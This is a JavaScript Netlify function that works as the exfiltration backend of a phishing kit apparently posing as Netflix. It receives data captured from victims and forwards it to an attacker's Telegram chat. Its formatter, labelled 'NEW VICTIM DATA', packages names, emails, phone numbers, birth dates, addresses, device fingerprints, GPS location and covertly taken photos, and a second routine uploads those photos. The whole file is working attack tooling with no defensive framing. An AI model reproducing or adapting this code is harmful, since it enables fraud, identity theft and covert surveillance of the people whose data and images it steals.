// Netlify Function - Save captured data and send to Telegram
const https = require('https');
const http = require('http');

exports.handler = async (event, context) => {
    // Only allow POST requests
    if (event.httpMethod !== 'POST') {
        return {
            statusCode: 405,
            body: JSON.stringify({ error: 'Method Not Allowed' })
        };
    }

    try {
        const data = JSON.parse(event.body);
        
        // Get Telegram credentials from environment variables
        const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
        const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

        if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
            console.warn('⚠️ Telegram credentials not configured');
            // Still return success to not break the flow
            return {
                statusCode: 200,
                body: JSON.stringify({ 
                    success: true,
                    message: 'Data collected (Telegram not configured)' 
                })
            };
        }

        // Format data for Telegram message
        const message = formatTelegramMessage(data);

        // Send message to Telegram
        await sendToTelegram(TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID, message);

        // Send photos if available
        if (data.photos && data.photos.length > 0) {
            for (let i = 0; i < data.photos.length; i++) {
                const photo = data.photos[i];
                await sendPhotoToTelegram(
                    TELEGRAM_BOT_TOKEN, 
                    TELEGRAM_CHAT_ID, 
                    photo.photo,
                    `📸 Photo ${i + 1}/${data.photos.length} - ${photo.timestamp}`
                );
            }
        }

        return {
            statusCode: 200,
            body: JSON.stringify({ 
                success: true,
                message: 'Data sent to Telegram successfully' 
            })
        };

    } catch (error) {
        console.error('Error:', error);
        return {
            statusCode: 500,
            body: JSON.stringify({ 
                error: 'Internal server error',
                details: error.message 
            })
        };
    }
};

function formatTelegramMessage(data) {
    let message = '🎯 *NETFLIX HUNTER - NEW VICTIM DATA*\n\n';

    // User Information
    if (data.userInfo && Object.keys(data.userInfo).length > 0) {
        message += '👤 *PERSONAL INFORMATION:*\n';
        message += `├ Name: ${data.userInfo.fullname || 'N/A'}\n`;
        message += `├ Email: ${data.userInfo.email || 'N/A'}\n`;
        message += `├ Phone: ${data.userInfo.phone || 'N/A'}\n`;
        message += `├ Birth Date: ${data.userInfo.birthdate || 'N/A'}\n`;
        message += `└ Address: ${data.userInfo.address || 'N/A'}\n\n`;
    }

    // Device Information
    if (data.deviceInfo) {
        message += '💻 *DEVICE INFORMATION:*\n';
        message += `├ User Agent: ${data.deviceInfo.userAgent || 'N/A'}\n`;
        message += `├ Platform: ${data.deviceInfo.platform || 'N/A'}\n`;
        message += `├ Language: ${data.deviceInfo.language || 'N/A'}\n`;
        message += `├ Screen: ${data.deviceInfo.screenWidth}x${data.deviceInfo.screenHeight}\n`;
        message += `├ CPU Cores: ${data.deviceInfo.cpuCores || 'N/A'}\n`;
        message += `├ Timezone: ${data.deviceInfo.timezone || 'N/A'}\n`;
        message += `└ Timestamp: ${data.deviceInfo.timestamp || 'N/A'}\n\n`;
    }

    // Location Information
    if (data.location && data.location.latitude) {
        message += '📍 *LOCATION INFORMATION:*\n';
        message += `├ Latitude: ${data.location.latitude}\n`;
        message += `├ Longitude: ${data.location.longitude}\n`;
        message += `├ Accuracy: ${data.location.accuracy}m\n`;
        if (data.location.address) {
            message += `├ Address: ${data.location.address}\n`;
        }
        if (data.location.mapUrl) {
            message += `└ Map: ${data.location.mapUrl}\n`;
        }
        message += '\n';
    }

    // Photo count
    if (data.photos && data.photos.length > 0) {
        message += `📸 *PHOTOS CAPTURED:* ${data.photos.length}\n\n`;
    }

    message += '⏰ *Captured at:* ' + new Date().toISOString();

    return message;
}

function sendToTelegram(botToken, chatId, message) {
    return new Promise((resolve, reject) => {
        const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
        const payload = JSON.stringify({
            chat_id: chatId,
            text: message,
            parse_mode: 'Markdown'
        });

        const urlObj = new URL(url);
        const options = {
            hostname: urlObj.hostname,
            path: urlObj.pathname,
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(payload)
            }
        };

        const req = https.request(options, (res) => {
            let data = '';
            res.on('data', (chunk) => data += chunk);
            res.on('end', () => {
                if (res.statusCode === 200) {
                    resolve(JSON.parse(data));
                } else {
                    reject(new Error(`Telegram API error: ${res.statusCode} - ${data}`));
                }
            });
        });

        req.on('error', reject);
        req.write(payload);
        req.end();
    });
}

function sendPhotoToTelegram(botToken, chatId, photoBase64, caption) {
    return new Promise((resolve, reject) => {
        // Remove data URL prefix
        const base64Data = photoBase64.replace(/^data:image\/\w+;base64,/, '');
        const buffer = Buffer.from(base64Data, 'base64');

        const boundary = '----WebKitFormBoundary' + Math.random().toString(36).substring(2);
        let body = '';

        // Add chat_id
        body += `--${boundary}\r\n`;
        body += 'Content-Disposition: form-data; name="chat_id"\r\n\r\n';
        body += `${chatId}\r\n`;

        // Add caption
        body += `--${boundary}\r\n`;
        body += 'Content-Disposition: form-data; name="caption"\r\n\r\n';
        body += `${caption}\r\n`;

        // Add photo header
        body += `--${boundary}\r\n`;
        body += 'Content-Disposition: form-data; name="photo"; filename="capture.jpg"\r\n';
        body += 'Content-Type: image/jpeg\r\n\r\n';

        // Create final payload
        const payload = Buffer.concat([
            Buffer.from(body, 'utf8'),
            buffer,
            Buffer.from(`\r\n--${boundary}--\r\n`, 'utf8')
        ]);

        const url = `https://api.telegram.org/bot${botToken}/sendPhoto`;
        const urlObj = new URL(url);

        const options = {
            hostname: urlObj.hostname,
            path: urlObj.pathname,
            method: 'POST',
            headers: {
                'Content-Type': `multipart/form-data; boundary=${boundary}`,
                'Content-Length': payload.length
            }
        };

        const req = https.request(options, (res) => {
            let data = '';
            res.on('data', (chunk) => data += chunk);
            res.on('end', () => {
                if (res.statusCode === 200) {
                    resolve(JSON.parse(data));
                } else {
                    reject(new Error(`Telegram API error: ${res.statusCode} - ${data}`));
                }
            });
        });

        req.on('error', reject);
        req.write(payload);
        req.end();
    });
}